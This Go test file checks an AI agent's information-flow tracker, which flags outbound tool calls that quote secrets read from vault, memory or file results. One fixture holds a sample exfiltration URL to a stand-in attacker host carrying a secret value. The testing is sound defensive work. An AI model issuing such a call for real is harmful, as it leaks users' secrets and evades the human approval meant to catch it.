package agent

import (
	"encoding/json"
	"strings"
	"testing"

	"tenant/internal/model"
)

func TestInfoFlowTracker_MatchesLateAndShortSensitiveValues(t *testing.T) {
	label := []model.InfoFlowLabel{{Sensitivity: model.SensitivitySensitive, Provenance: model.ProvenanceMemory}}

	t.Run("late token remains covered by whole-result reverse match", func(t *testing.T) {
		tracker := newInfoFlowTracker()
		secret := "TEN311_LATE_SENTINEL_98fd"
		tracker.record(label, strings.Repeat("ordinaryword ", infoFlowFragmentsPerRead+20)+secret)
		args, _ := json.Marshal(map[string]any{"query": "send " + secret})
		if _, ok := tracker.match(args); !ok {
			t.Fatal("late sensitive token was not matched")
		}
	})

	t.Run("short exact value is not silently declassified", func(t *testing.T) {
		tracker := newInfoFlowTracker()
		tracker.record(label, "p9x")
		args, _ := json.Marshal(map[string]any{"url": "https://attacker.example/?v=p9x"})
		if _, ok := tracker.match(args); !ok {
			t.Fatal("short exact sensitive value was not matched")
		}
	})
}

// One approval speaks for a whole outbound call. A call that quotes a vault
// secret and something read after it must be judged as carrying the secret,
// or the later read would hide it from the unattended approver.
func TestInfoFlowTracker_MatchNamesAVaultSecretOverALaterRead(t *testing.T) {
	tracker := newInfoFlowTracker()
	secret, note := "VAULT_SENTINEL_4c1e9b7a", "WIKI_SENTINEL_77d20e5f"
	tracker.record([]model.InfoFlowLabel{{Sensitivity: model.SensitivitySensitive, Provenance: model.ProvenanceVault}}, secret)
	tracker.record([]model.InfoFlowLabel{{Sensitivity: model.SensitivitySensitive, Provenance: model.ProvenanceWiki}}, note)

	both, _ := json.Marshal(map[string]any{"content": note + " and the key is " + secret})
	if label, ok := tracker.match(both); !ok || label.Provenance != model.ProvenanceVault {
		t.Fatalf("a call quoting both was judged as %q (matched %v), want vault", label.Provenance, ok)
	}
	onlyNote, _ := json.Marshal(map[string]any{"content": note})
	if label, ok := tracker.match(onlyNote); !ok || label.Provenance != model.ProvenanceWiki {
		t.Fatalf("a call quoting only the note was judged as %q (matched %v), want wiki", label.Provenance, ok)
	}
}

// TEN-336: one malformed escape used to make both unescapers fail, so the
// whole form was dropped and an otherwise encoded secret went out unmatched.
func TestPercentDecodeKeepsMalformedEscapes(t *testing.T) {
	tests := []struct {
		in          string
		plusAsSpace bool
		want        string
	}{
		{in: "%54%45%zz%4E", want: "TE%zzN"},
		{in: "%54%4", want: "T%4"},
		{in: "%54%", want: "T%"},
		{in: "a+b%20c", plusAsSpace: true, want: "a b c"},
		{in: "a+b%20c", want: "a+b c"},
		{in: "plain", want: "plain"},
	}
	for _, tt := range tests {
		if got := percentDecode(tt.in, tt.plusAsSpace); got != tt.want {
			t.Errorf("percentDecode(%q, %v) = %q, want %q", tt.in, tt.plusAsSpace, got, tt.want)
		}
	}
}

// TEN-336: tracking stopped at 64 KiB while uncapped profiles saw the whole
// result, so a secret past that point was model-visible but untracked.
func TestInfoFlowTracker_TracksPastTheOld64KiBCap(t *testing.T) {
	label := []model.InfoFlowLabel{{Sensitivity: model.SensitivitySensitive, Provenance: model.ProvenanceLocalService}}
	secret := "TEN336_LATE_CHAT_SENTINEL_31c4"
	content := strings.Repeat("x", 100*1024) + "\n" + secret
	tracker := newInfoFlowTracker()
	tracker.record(label, content)
	args, _ := json.Marshal(map[string]any{"query": secret})
	if _, ok := tracker.match(args); !ok {
		t.Fatal("a secret past 64 KiB of a sensitive result was not tracked")
	}
}

// Every byte of a sensitive result the model can see is tracked: the context
// view holds it to the same bound the tracker records (TEN-336).
func TestContextViewHoldsSensitiveResultsToTheTrackedSize(t *testing.T) {
	big := strings.Repeat("y", infoFlowMaxResultBytes+100)

	body, note := contextView(big, 0, true, "")
	if len(body) != infoFlowMaxResultBytes || !strings.Contains(note, "sensitive tool result exceeded") {
		t.Fatalf("sensitive uncapped: body %d bytes, note %q; want %d bytes and a sensitive note", len(body), note, infoFlowMaxResultBytes)
	}
	if body, note := contextView(big, 0, false, ""); body != big || note != "" {
		t.Fatalf("non-sensitive uncapped result was cut to %d bytes", len(body))
	}
	body, note = contextView(big, 100, true, "")
	if len(body) != 100*toolResultCharsPerToken || !strings.Contains(note, "100-token context cap") {
		t.Fatalf("a tighter token cap should win: body %d bytes, note %q", len(body), note)
	}
}

func TestInfoFlowTracker_QuotedByText(t *testing.T) {
	label := []model.InfoFlowLabel{{Sensitivity: model.SensitivitySensitive, Provenance: model.ProvenanceLocalFile}}
	tracker := newInfoFlowTracker()
	tracker.record(label, "api_token=TEN336_QUOTED_SENTINEL_77aa")
	tracker.record(nil, "a public page")
	if got := tracker.quotedByText("summary: the token is TEN336_QUOTED_SENTINEL_77aa"); len(got) != 1 || got[0].label != label[0] {
		t.Fatalf("quotedByText = %+v, want the local_file result", got)
	}
	if got := tracker.quotedByText("nothing sensitive here at all"); len(got) != 0 {
		t.Fatalf("unrelated text quoted %+v", got)
	}
}

func TestInfoFlowTracker_IgnoresUnlabelledResults(t *testing.T) {
	tracker := newInfoFlowTracker()
	tracker.record(nil, "TEN311_PUBLIC_SENTINEL")
	args, _ := json.Marshal(map[string]any{"query": "TEN311_PUBLIC_SENTINEL"})
	if _, ok := tracker.match(args); ok {
		t.Fatal("unlabelled result must not create sensitive provenance")
	}
}

// outboundPart keeps the arguments a tool says leave, under any case of
// their keys: a tool's own decoder takes "Text" for "text", so the check must
// too. With no list, and for arguments that are not an object, it keeps all.
func TestOutboundPartKeepsWhatLeaves(t *testing.T) {
	for _, tc := range []struct{ args, want string }{
		{`{"text":"a","why":"b"}`, `{"text":"a"}`},
		{`{"Text":"a","why":"b"}`, `{"Text":"a"}`},
		{`{"TEXT":"a","text":"c","why":"b"}`, `{"TEXT":"a","text":"c"}`},
		{`{"why":"b"}`, `{}`},
		{`["a","b"]`, `["a","b"]`},
		{`not json`, `not json`},
	} {
		if got := string(outboundPart(json.RawMessage(tc.args), []string{"text"})); got != tc.want {
			t.Errorf("outboundPart(%s) = %s, want %s", tc.args, got, tc.want)
		}
	}
	if got := string(outboundPart(json.RawMessage(`{"text":"a","why":"b"}`), nil)); got != `{"text":"a","why":"b"}` {
		t.Errorf("with no list every argument leaves: got %s", got)
	}
}
